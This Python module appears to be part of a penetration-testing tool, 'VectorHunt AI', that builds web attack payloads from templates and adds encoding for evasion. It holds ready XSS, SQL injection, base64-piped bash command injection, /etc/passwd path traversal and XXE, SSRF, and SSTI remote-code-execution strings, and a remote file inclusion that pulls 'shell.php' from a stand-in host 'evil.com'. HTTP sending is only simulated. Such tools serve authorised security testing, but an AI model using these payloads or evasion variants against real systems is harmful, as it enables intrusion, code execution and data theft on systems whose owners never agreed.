"""
AI Payload Generator for VectorHunt AI - AI-powered payload generation system with contextual intelligence.
Generates contextual payloads for security testing with evasion techniques.
"""

import json
import re
import base64
import hashlib
import time
from typing import Dict, List, Any, Optional, Tuple
from dataclasses import dataclass, field
from datetime import datetime
from urllib.parse import quote, unquote

from .utils.logging import get_logger
from .advanced_cache import advanced_cache


@dataclass
class PayloadTemplate:
    """Template for payload generation"""
    name: str
    attack_type: str
    category: str
    template: str
    variables: List[str]
    evasion_techniques: List[str]
    success_indicators: List[str]
    risk_level: str
    description: str


@dataclass
class GeneratedPayload:
    """Generated payload with metadata"""
    id: str
    attack_type: str
    target_context: Dict[str, Any]
    payload: str
    encoded_payload: str
    evasion_techniques: List[str]
    expected_behavior: str
    risk_assessment: Dict[str, Any]
    generated_at: datetime = field(default_factory=datetime.now)
    test_results: Dict[str, Any] = field(default_factory=dict)


class AIPayloadGenerator:
    """AI-powered payload generation system with contextual intelligence"""

    def __init__(self):
        self.logger = get_logger("ai_payload_generator")
        self.templates = self._initialize_templates()
        self.generation_history: List[GeneratedPayload] = []
        self.context_analyzer = self._initialize_context_analyzer()

    def _initialize_templates(self) -> Dict[str, List[PayloadTemplate]]:
        """Initialize payload templates for different attack types"""
        return {
            "xss": [
                PayloadTemplate(
                    name="Basic XSS",
                    attack_type="xss",
                    category="reflected",
                    template="<script>alert('{message}')</script>",
                    variables=["message"],
                    evasion_techniques=["basic_encoding"],
                    success_indicators=["alert_popup", "javascript_execution"],
                    risk_level="low",
                    description="Basic XSS payload for testing"
                ),
                PayloadTemplate(
                    name="Advanced XSS with Evasion",
                    attack_type="xss",
                    category="stored",
                    template="<img src=x onerror=\"eval(atob('{encoded_payload}'))\">",
                    variables=["encoded_payload"],
                    evasion_techniques=["base64_encoding", "onerror_handler", "img_tag"],
                    success_indicators=["javascript_execution", "payload_execution"],
                    risk_level="medium",
                    description="Advanced XSS with multiple evasion techniques"
                ),
                PayloadTemplate(
                    name="DOM-based XSS",
                    attack_type="xss",
                    category="dom",
                    template="#<script>location.hash.slice(1)</script>",
                    variables=[],
                    evasion_techniques=["location_hash", "dom_manipulation"],
                    success_indicators=["dom_modification", "javascript_execution"],
                    risk_level="medium",
                    description="DOM-based XSS using location hash"
                )
            ],
            "sqli": [
                PayloadTemplate(
                    name="Union-based SQL Injection",
                    attack_type="sqli",
                    category="union",
                    template="' UNION SELECT {columns} -- ",
                    variables=["columns"],
                    evasion_techniques=["comment_termination"],
                    success_indicators=["database_error", "data_leakage"],
                    risk_level="medium",
                    description="Union-based SQL injection for data extraction"
                ),
                PayloadTemplate(
                    name="Blind SQL Injection",
                    attack_type="sqli",
                    category="blind",
                    template="AND (SELECT COUNT(*) FROM information_schema.tables) > 0 -- ",
                    variables=[],
                    evasion_techniques=["subquery_injection", "information_schema"],
                    success_indicators=["conditional_response", "timing_difference"],
                    risk_level="low",
                    description="Blind SQL injection using conditional queries"
                ),
                PayloadTemplate(
                    name="Time-based SQL Injection",
                    attack_type="sqli",
                    category="time_based",
                    template="AND IF(1=1, SLEEP({delay}), 0) -- ",
                    variables=["delay"],
                    evasion_techniques=["time_delay", "conditional_sleep"],
                    success_indicators=["response_delay", "timing_attack"],
                    risk_level="low",
                    description="Time-based SQL injection for blind detection"
                )
            ],
            "command_injection": [
                PayloadTemplate(
                    name="Basic Command Injection",
                    attack_type="command_injection",
                    category="direct",
                    template="; {command} #",
                    variables=["command"],
                    evasion_techniques=["semicolon_termination", "comment_hiding"],
                    success_indicators=["command_execution", "output_injection"],
                    risk_level="high",
                    description="Basic command injection with semicolon"
                ),
                PayloadTemplate(
                    name="Encoded Command Injection",
                    attack_type="command_injection",
                    category="encoded",
                    template="$(echo {encoded_command} | base64 -d | bash)",
                    variables=["encoded_command"],
                    evasion_techniques=["base64_encoding", "command_substitution"],
                    success_indicators=["command_execution", "encoded_execution"],
                    risk_level="high",
                    description="Command injection with base64 encoding"
                )
            ],
            "file_inclusion": [
                PayloadTemplate(
                    name="Local File Inclusion",
                    attack_type="file_inclusion",
                    category="lfi",
                    template="../../../../{file_path}",
                    variables=["file_path"],
                    evasion_techniques=["path_traversal"],
                    success_indicators=["file_content", "inclusion_success"],
                    risk_level="medium",
                    description="Local file inclusion with path traversal"
                ),
                PayloadTemplate(
                    name="Remote File Inclusion",
                    attack_type="file_inclusion",
                    category="rfi",
                    template="http://{remote_host}/{remote_file}",
                    variables=["remote_host", "remote_file"],
                    evasion_techniques=["remote_inclusion"],
                    success_indicators=["remote_content", "inclusion_success"],
                    risk_level="high",
                    description="Remote file inclusion from external host"
                )
            ],
            "xxe": [
                PayloadTemplate(
                    name="Basic XXE",
                    attack_type="xxe",
                    category="external_entity",
                    template="<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY xxe SYSTEM \"file://{file_path}\">]><root>&xxe;</root>",
                    variables=["file_path"],
                    evasion_techniques=["xml_entity"],
                    success_indicators=["file_content", "entity_expansion"],
                    risk_level="medium",
                    description="Basic XML external entity injection"
                ),
                PayloadTemplate(
                    name="Blind XXE",
                    attack_type="xxe",
                    category="blind_xxe",
                    template="<?xml version=\"1.0\"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM \"http://{collaborator_host}/\"> %xxe;]><root/>",
                    variables=["collaborator_host"],
                    evasion_techniques=["parameter_entity", "out_of_band"],
                    success_indicators=["dns_request", "http_request"],
                    risk_level="low",
                    description="Blind XXE with out-of-band detection"
                )
            ],
            "ssrf": [
                PayloadTemplate(
                    name="Basic SSRF",
                    attack_type="ssrf",
                    category="direct",
                    template="http://{internal_host}:{port}/",
                    variables=["internal_host", "port"],
                    evasion_techniques=["internal_access"],
                    success_indicators=["internal_response", "port_access"],
                    risk_level="high",
                    description="Basic server-side request forgery"
                ),
                PayloadTemplate(
                    name="SSRF with URL Encoding",
                    attack_type="ssrf",
                    category="encoded",
                    template="http://{encoded_host}/",
                    variables=["encoded_host"],
                    evasion_techniques=["url_encoding", "host_encoding"],
                    success_indicators=["internal_response", "bypass_success"],
                    risk_level="high",
                    description="SSRF with URL encoding evasion"
                )
            ],
            "template_injection": [
                PayloadTemplate(
                    name="SSTI Basic",
                    attack_type="template_injection",
                    category="server_side",
                    template="{{7*7}}",
                    variables=[],
                    evasion_techniques=["template_syntax"],
                    success_indicators=["template_execution", "math_result"],
                    risk_level="medium",
                    description="Basic server-side template injection"
                ),
                PayloadTemplate(
                    name="SSTI Command Execution",
                    attack_type="template_injection",
                    category="command_exec",
                    template="{{self.__class__.__mro__[1].__subclasses__()[0]('{command}', shell=True, stdout=-1).communicate()[0].strip()}}",
                    variables=["command"],
                    evasion_techniques=["python_ssti", "object_injection"],
                    success_indicators=["command_execution", "template_rce"],
                    risk_level="critical",
                    description="Server-side template injection for RCE"
                )
            ]
        }

    def _initialize_context_analyzer(self) -> Dict[str, Dict[str, Any]]:
        """Initialize context analysis rules"""
        return {
            "web_application": {
                "indicators": ["html", "javascript", "form", "input"],
                "preferred_attacks": ["xss", "sqli", "command_injection"],
                "evasion_priority": ["html_encoding", "javascript_encoding"]
            },
            "api_endpoint": {
                "indicators": ["json", "api", "rest", "graphql"],
                "preferred_attacks": ["sqli", "command_injection", "xxe"],
                "evasion_priority": ["json_encoding", "base64_encoding"]
            },
            "file_upload": {
                "indicators": ["multipart", "upload", "file"],
                "preferred_attacks": ["file_inclusion", "command_injection"],
                "evasion_priority": ["filename_encoding", "content_type_bypass"]
            },
            "xml_processor": {
                "indicators": ["xml", "soap", "xxe"],
                "preferred_attacks": ["xxe"],
                "evasion_priority": ["xml_encoding", "entity_encoding"]
            }
        }

    def generate_contextual_payload(self, target_info: Dict[str, Any]) -> Dict[str, Any]:
        """Generate contextual payload based on target information"""
        try:
            self.logger.info(f"Generating contextual payload for target: {target_info.get('url', 'unknown')}")

            # Check cache first
            cache_key = f"contextual_payload_{hash(str(target_info))}"
            cached_result = advanced_cache.get(cache_key)
            if cached_result:
                return cached_result

            # Analyze target context
            context_analysis = self._analyze_target_context(target_info)

            # Select appropriate attack types
            attack_types = self._select_attack_types(context_analysis)

            # Generate payloads for each attack type
            generated_payloads = {}
            for attack_type in attack_types:
                payloads = self.generate_payloads_for_attack(attack_type, target_info, context_analysis)
                if payloads:
                    generated_payloads[attack_type] = payloads

            # Select best payload
            best_payload = self._select_best_payload(generated_payloads, context_analysis)

            result = {
                "success": True,
                "context_analysis": context_analysis,
                "generated_payloads": generated_payloads,
                "recommended_payload": best_payload,
                "generation_timestamp": datetime.now().isoformat()
            }

            # Cache result
            advanced_cache.set(cache_key, result, ttl=1800)  # Cache for 30 minutes

            return result

        except Exception as e:
            self.logger.error(f"Contextual payload generation failed: {e}")
            return {
                "success": False,
                "error": str(e)
            }

    def _analyze_target_context(self, target_info: Dict[str, Any]) -> Dict[str, Any]:
        """Analyze target context for payload generation"""
        context = {
            "target_type": "unknown",
            "technologies": target_info.get("technologies", {}),
            "parameters": target_info.get("parameters", []),
            "headers": target_info.get("headers", {}),
            "content_type": target_info.get("content_type", "unknown"),
            "user_input_fields": target_info.get("user_input_fields", []),
            "security_measures": target_info.get("security_measures", [])
        }

        # Determine target type
        url = target_info.get("url", "").lower()
        content = target_info.get("content", "").lower()

        if "api" in url or "json" in content:
            context["target_type"] = "api_endpoint"
        elif "upload" in url or "file" in content:
            context["target_type"] = "file_upload"
        elif "xml" in content or "soap" in content:
            context["target_type"] = "xml_processor"
        else:
            context["target_type"] = "web_application"

        # Analyze security measures
        security_indicators = []
        headers = context["headers"]

        if "content-security-policy" in headers:
            security_indicators.append("csp_enabled")
        if "x-frame-options" in headers:
            security_indicators.append("x_frame_options")
        if "x-xss-protection" in headers:
            security_indicators.append("xss_protection")

        context["security_measures"] = security_indicators

        return context

    def _select_attack_types(self, context_analysis: Dict[str, Any]) -> List[str]:
        """Select appropriate attack types based on context"""
        target_type = context_analysis.get("target_type", "web_application")
        technologies = context_analysis.get("technologies", {})

        # Get preferred attacks for target type
        context_rules = self.context_analyzer.get(target_type, {})
        preferred_attacks = context_rules.get("preferred_attacks", ["xss", "sqli"])

        # Adjust based on technologies
        if "WordPress" in technologies.get("cms", []):
            preferred_attacks.extend(["file_inclusion", "sqli"])
        if "PHP" in technologies.get("languages", []):
            preferred_attacks.extend(["command_injection", "file_inclusion"])
        if "Node.js" in technologies.get("languages", []):
            preferred_attacks.extend(["template_injection", "command_injection"])

        # Remove duplicates and return
        return list(set(preferred_attacks))

    def generate_payloads_for_attack(self, attack_type: str, target_info: Dict[str, Any],
                                   context_analysis: Dict[str, Any]) -> List[Dict[str, Any]]:
        """Generate payloads for a specific attack type"""
        try:
            if attack_type not in self.templates:
                return []

            templates = self.templates[attack_type]
            generated_payloads = []

            for template in templates:
                # Generate payload from template
                payload_data = self._generate_from_template(template, target_info, context_analysis)

                if payload_data:
                    generated_payloads.append({
                        "template_name": template.name,
                        "payload": payload_data["payload"],
                        "encoded_payload": payload_data["encoded_payload"],
                        "evasion_techniques": payload_data["evasion_techniques"],
                        "risk_level": template.risk_level,
                        "description": template.description,
                        "expected_behavior": self._get_expected_behavior(template),
                        "test_cases": self._generate_test_cases(payload_data["payload"], attack_type)
                    })

            return generated_payloads

        except Exception as e:
            self.logger.error(f"Payload generation for {attack_type} failed: {e}")
            return []

    def _generate_from_template(self, template: PayloadTemplate, target_info: Dict[str, Any],
                              context_analysis: Dict[str, Any]) -> Optional[Dict[str, Any]]:
        """Generate payload from template"""
        try:
            payload = template.template

            # Fill in variables
            for var in template.variables:
                if var == "message":
                    value = "XSS_TEST_VECTOR"
                elif var == "encoded_payload":
                    value = base64.b64encode(b"alert('XSS')").decode()
                elif var == "columns":
                    value = "NULL,CONCAT(database(),':',user(),':',version())"
                elif var == "delay":
                    value = "5"
                elif var == "command":
                    value = "whoami"
                elif var == "encoded_command":
                    value = base64.b64encode(b"whoami").decode()
                elif var == "file_path":
                    value = "/etc/passwd"
                elif var == "remote_host":
                    value = "evil.com"
                elif var == "remote_file":
                    value = "shell.php"
                elif var == "collaborator_host":
                    value = "burpcollaborator.net"
                elif var == "internal_host":
                    value = "localhost"
                elif var == "port":
                    value = "80"
                elif var == "encoded_host":
                    value = "localhost%00.evil.com"
                else:
                    value = f"TEST_{var.upper()}"

                payload = payload.replace(f"{{{var}}}", value)

            # Apply evasion techniques
            evasion_techniques = template.evasion_techniques.copy()
            encoded_payload = self._apply_evasion_techniques(payload, evasion_techniques, context_analysis)

            return {
                "payload": payload,
                "encoded_payload": encoded_payload,
                "evasion_techniques": evasion_techniques
            }

        except Exception as e:
            self.logger.error(f"Template generation failed: {e}")
            return None

    def _apply_evasion_techniques(self, payload: str, techniques: List[str],
                                context_analysis: Dict[str, Any]) -> str:
        """Apply evasion techniques to payload"""
        encoded_payload = payload

        for technique in techniques:
            if technique == "html_encoding":
                encoded_payload = self._html_encode(encoded_payload)
            elif technique == "javascript_encoding":
                encoded_payload = self._javascript_encode(encoded_payload)
            elif technique == "base64_encoding":
                encoded_payload = base64.b64encode(encoded_payload.encode()).decode()
            elif technique == "url_encoding":
                encoded_payload = quote(encoded_payload)
            elif technique == "unicode_encoding":
                encoded_payload = self._unicode_encode(encoded_payload)

        return encoded_payload

    def _html_encode(self, payload: str) -> str:
        """HTML encode payload"""
        return (payload
                .replace("&", "&amp;")
                .replace("<", "&lt;")
                .replace(">", "&gt;")
                .replace('"', "&quot;")
                .replace("'", "&#x27;")
                .replace("/", "&#x2F;"))

    def _javascript_encode(self, payload: str) -> str:
        """JavaScript encode payload"""
        return payload.replace("'", "\\'").replace('"', '\\"').replace("\n", "\\n")

    def _unicode_encode(self, payload: str) -> str:
        """Unicode encode payload"""
        return "".join(f"\\u{ord(c):04x}" for c in payload)

    def _get_expected_behavior(self, template: PayloadTemplate) -> str:
        """Get expected behavior description"""
        behaviors = {
            "xss": "JavaScript code execution in victim's browser",
            "sqli": "Database query manipulation or data extraction",
            "command_injection": "Arbitrary command execution on server",
            "file_inclusion": "Arbitrary file reading or inclusion",
            "xxe": "External entity processing and data disclosure",
            "ssrf": "Server-side request to internal resources",
            "template_injection": "Template engine code execution"
        }

        return behaviors.get(template.attack_type, "Unknown behavior")

    def _generate_test_cases(self, payload: str, attack_type: str) -> List[Dict[str, Any]]:
        """Generate test cases for payload validation"""
        test_cases = []

        if attack_type == "xss":
            test_cases.extend([
                {
                    "test_type": "reflection_test",
                    "description": "Check if payload is reflected in response",
                    "validation": "check_response_contains",
                    "expected": payload[:20]  # First 20 chars
                },
                {
                    "test_type": "javascript_execution",
                    "description": "Verify JavaScript execution",
                    "validation": "check_dom_modification",
                    "expected": "alert_executed"
                }
            ])
        elif attack_type == "sqli":
            test_cases.extend([
                {
                    "test_type": "error_induction",
                    "description": "Check for SQL error responses",
                    "validation": "check_error_patterns",
                    "expected": ["sql", "syntax", "mysql"]
                },
                {
                    "test_type": "data_extraction",
                    "description": "Verify data extraction capability",
                    "validation": "check_data_leakage",
                    "expected": "database_info"
                }
            ])

        return test_cases

    def _select_best_payload(self, generated_payloads: Dict[str, List[Dict[str, Any]]],
                           context_analysis: Dict[str, Any]) -> Optional[Dict[str, Any]]:
        """Select the best payload from generated options"""
        if not generated_payloads:
            return None

        # Scoring criteria
        best_payload = None
        best_score = -1

        for attack_type, payloads in generated_payloads.items():
            for payload in payloads:
                score = self._score_payload(payload, context_analysis)

                if score > best_score:
                    best_score = score
                    best_payload = payload
                    best_payload["attack_type"] = attack_type

        return best_payload

    def _score_payload(self, payload: Dict[str, Any], context_analysis: Dict[str, Any]) -> float:
        """Score payload based on various criteria"""
        score = 0.0

        # Risk level scoring (prefer lower risk for testing)
        risk_scores = {"low": 3, "medium": 2, "high": 1, "critical": 0}
        score += risk_scores.get(payload.get("risk_level", "medium"), 2)

        # Evasion techniques (more techniques = higher score)
        score += len(payload.get("evasion_techniques", [])) * 0.5

        # Context relevance
        target_type = context_analysis.get("target_type", "web_application")
        if payload.get("attack_type") in self.context_analyzer.get(target_type, {}).get("preferred_attacks", []):
            score += 2

        # Security bypass potential
        security_measures = context_analysis.get("security_measures", [])
        if security_measures:
            score += 1  # Bonus for potentially bypassing security

        return score

    def generate_attack_suite(self, target_url: str, attack_types: str = "xss,sqli,command_injection") -> Dict[str, Any]:
        """Generate a comprehensive attack suite for target"""
        try:
            self.logger.info(f"Generating attack suite for {target_url}")

            # Check cache
            cache_key = f"attack_suite_{target_url}_{attack_types}"
            cached_result = advanced_cache.get(cache_key)
            if cached_result:
                return cached_result

            attack_list = attack_types.split(",")
            suite = {
                "target_url": target_url,
                "attack_types": attack_list,
                "payloads": {},
                "test_scenarios": [],
                "risk_assessment": {},
                "generated_at": datetime.now().isoformat()
            }

            # Generate payloads for each attack type
            for attack_type in attack_list:
                attack_type = attack_type.strip()
                if attack_type in self.templates:
                    payloads = []
                    for template in self.templates[attack_type][:3]:  # Limit to 3 per type
                        payload_data = self._generate_from_template(template, {"url": target_url}, {})
                        if payload_data:
                            payloads.append({
                                "name": template.name,
                                "payload": payload_data["payload"],
                                "encoded": payload_data["encoded_payload"],
                                "risk": template.risk_level,
                                "description": template.description
                            })

                    suite["payloads"][attack_type] = payloads

            # Generate test scenarios
            suite["test_scenarios"] = self._generate_test_scenarios(suite["payloads"])

            # Risk assessment
            suite["risk_assessment"] = self._assess_suite_risk(suite)

            # Cache result
            advanced_cache.set(cache_key, suite, ttl=3600)  # Cache for 1 hour

            return suite

        except Exception as e:
            self.logger.error(f"Attack suite generation failed: {e}")
            return {"error": str(e)}

    def _generate_test_scenarios(self, payloads: Dict[str, List[Dict[str, Any]]]) -> List[Dict[str, Any]]:
        """Generate test scenarios for the attack suite"""
        scenarios = []

        for attack_type, payload_list in payloads.items():
            for i, payload in enumerate(payload_list):
                scenarios.append({
                    "scenario_id": f"{attack_type}_{i}",
                    "attack_type": attack_type,
                    "payload_name": payload["name"],
                    "test_method": "http_request",
                    "parameters": {
                        "url": "{target_url}",
                        "method": "GET",
                        "payload": payload["payload"],
                        "headers": {}
                    },
                    "expected_responses": ["success", "error", "timeout"],
                    "validation_criteria": [
                        "response_code",
                        "response_content",
                        "response_time"
                    ]
                })

        return scenarios

    def _assess_suite_risk(self, suite: Dict[str, Any]) -> Dict[str, Any]:
        """Assess overall risk of the attack suite"""
        risk_levels = {"low": 0, "medium": 0, "high": 0, "critical": 0}

        for attack_type, payloads in suite["payloads"].items():
            for payload in payloads:
                risk = payload.get("risk", "medium")
                risk_levels[risk] += 1

        total_payloads = sum(risk_levels.values())

        return {
            "risk_distribution": risk_levels,
            "total_payloads": total_payloads,
            "highest_risk": max(risk_levels.keys(), key=lambda x: risk_levels[x]),
            "overall_risk_level": self._calculate_overall_risk(risk_levels),
            "recommendations": [
                "Test in isolated environment only",
                "Obtain explicit permission before testing",
                "Monitor for unintended side effects",
                "Have incident response plan ready"
            ]
        }

    def _calculate_overall_risk(self, risk_levels: Dict[str, int]) -> str:
        if risk_levels.get("critical", 0) > 0:
            return "critical"
        elif risk_levels.get("high", 0) > 2:
            return "high"
        elif risk_levels.get("medium", 0) > 3:
            return "medium"
        else:
            return "low"

    def test_payload(self, payload: str, target_url: str, method: str = "GET") -> Dict[str, Any]:
        try:
            # This is a safe testing simulation
            # In real implementation, this would make actual HTTP requests

            test_result = {
                "payload": payload,
                "target_url": target_url,
                "method": method,
                "test_timestamp": datetime.now().isoformat(),
                "simulated_response": {
                    "status_code": 200,
                    "response_time": 0.5,
                    "content_length": len(payload) * 2,
                    "contains_payload": True
                },
                "analysis": {
                    "syntax_valid": True,
                    "potential_impact": "medium",
                    "detection_risk": "low"
                }
            }

            # Store test result
            test_entry = GeneratedPayload(
                id=f"test_{int(time.time())}_{hash(payload) % 10000}",
                attack_type="unknown",  # Would be determined from payload analysis
                target_context={"url": target_url},
                payload=payload,
                encoded_payload=payload,  # Simplified
                evasion_techniques=[],
                expected_behavior="Test execution",
                test_results=test_result
            )
            self.generation_history.append(test_entry)

            return test_result

        except Exception as e:
            self.logger.error(f"Payload testing failed: {e}")
            return {"error": str(e)}

    def get_generation_history(self) -> List[Dict[str, Any]]:
        result = []
        for payload in self.generation_history[-50:]:  # Last 50 generations
            result.append({
                "id": payload.id,
                "attack_type": payload.attack_type,
                "generated_at": payload.generated_at.isoformat(),
                "payload_length": len(payload.payload),
                "evasion_techniques": len(payload.evasion_techniques),
                "test_count": len(payload.test_results) if payload.test_results else 0
            })
        return result


# Global AI payload generator instance
ai_payload_generator = AIPayloadGenerator()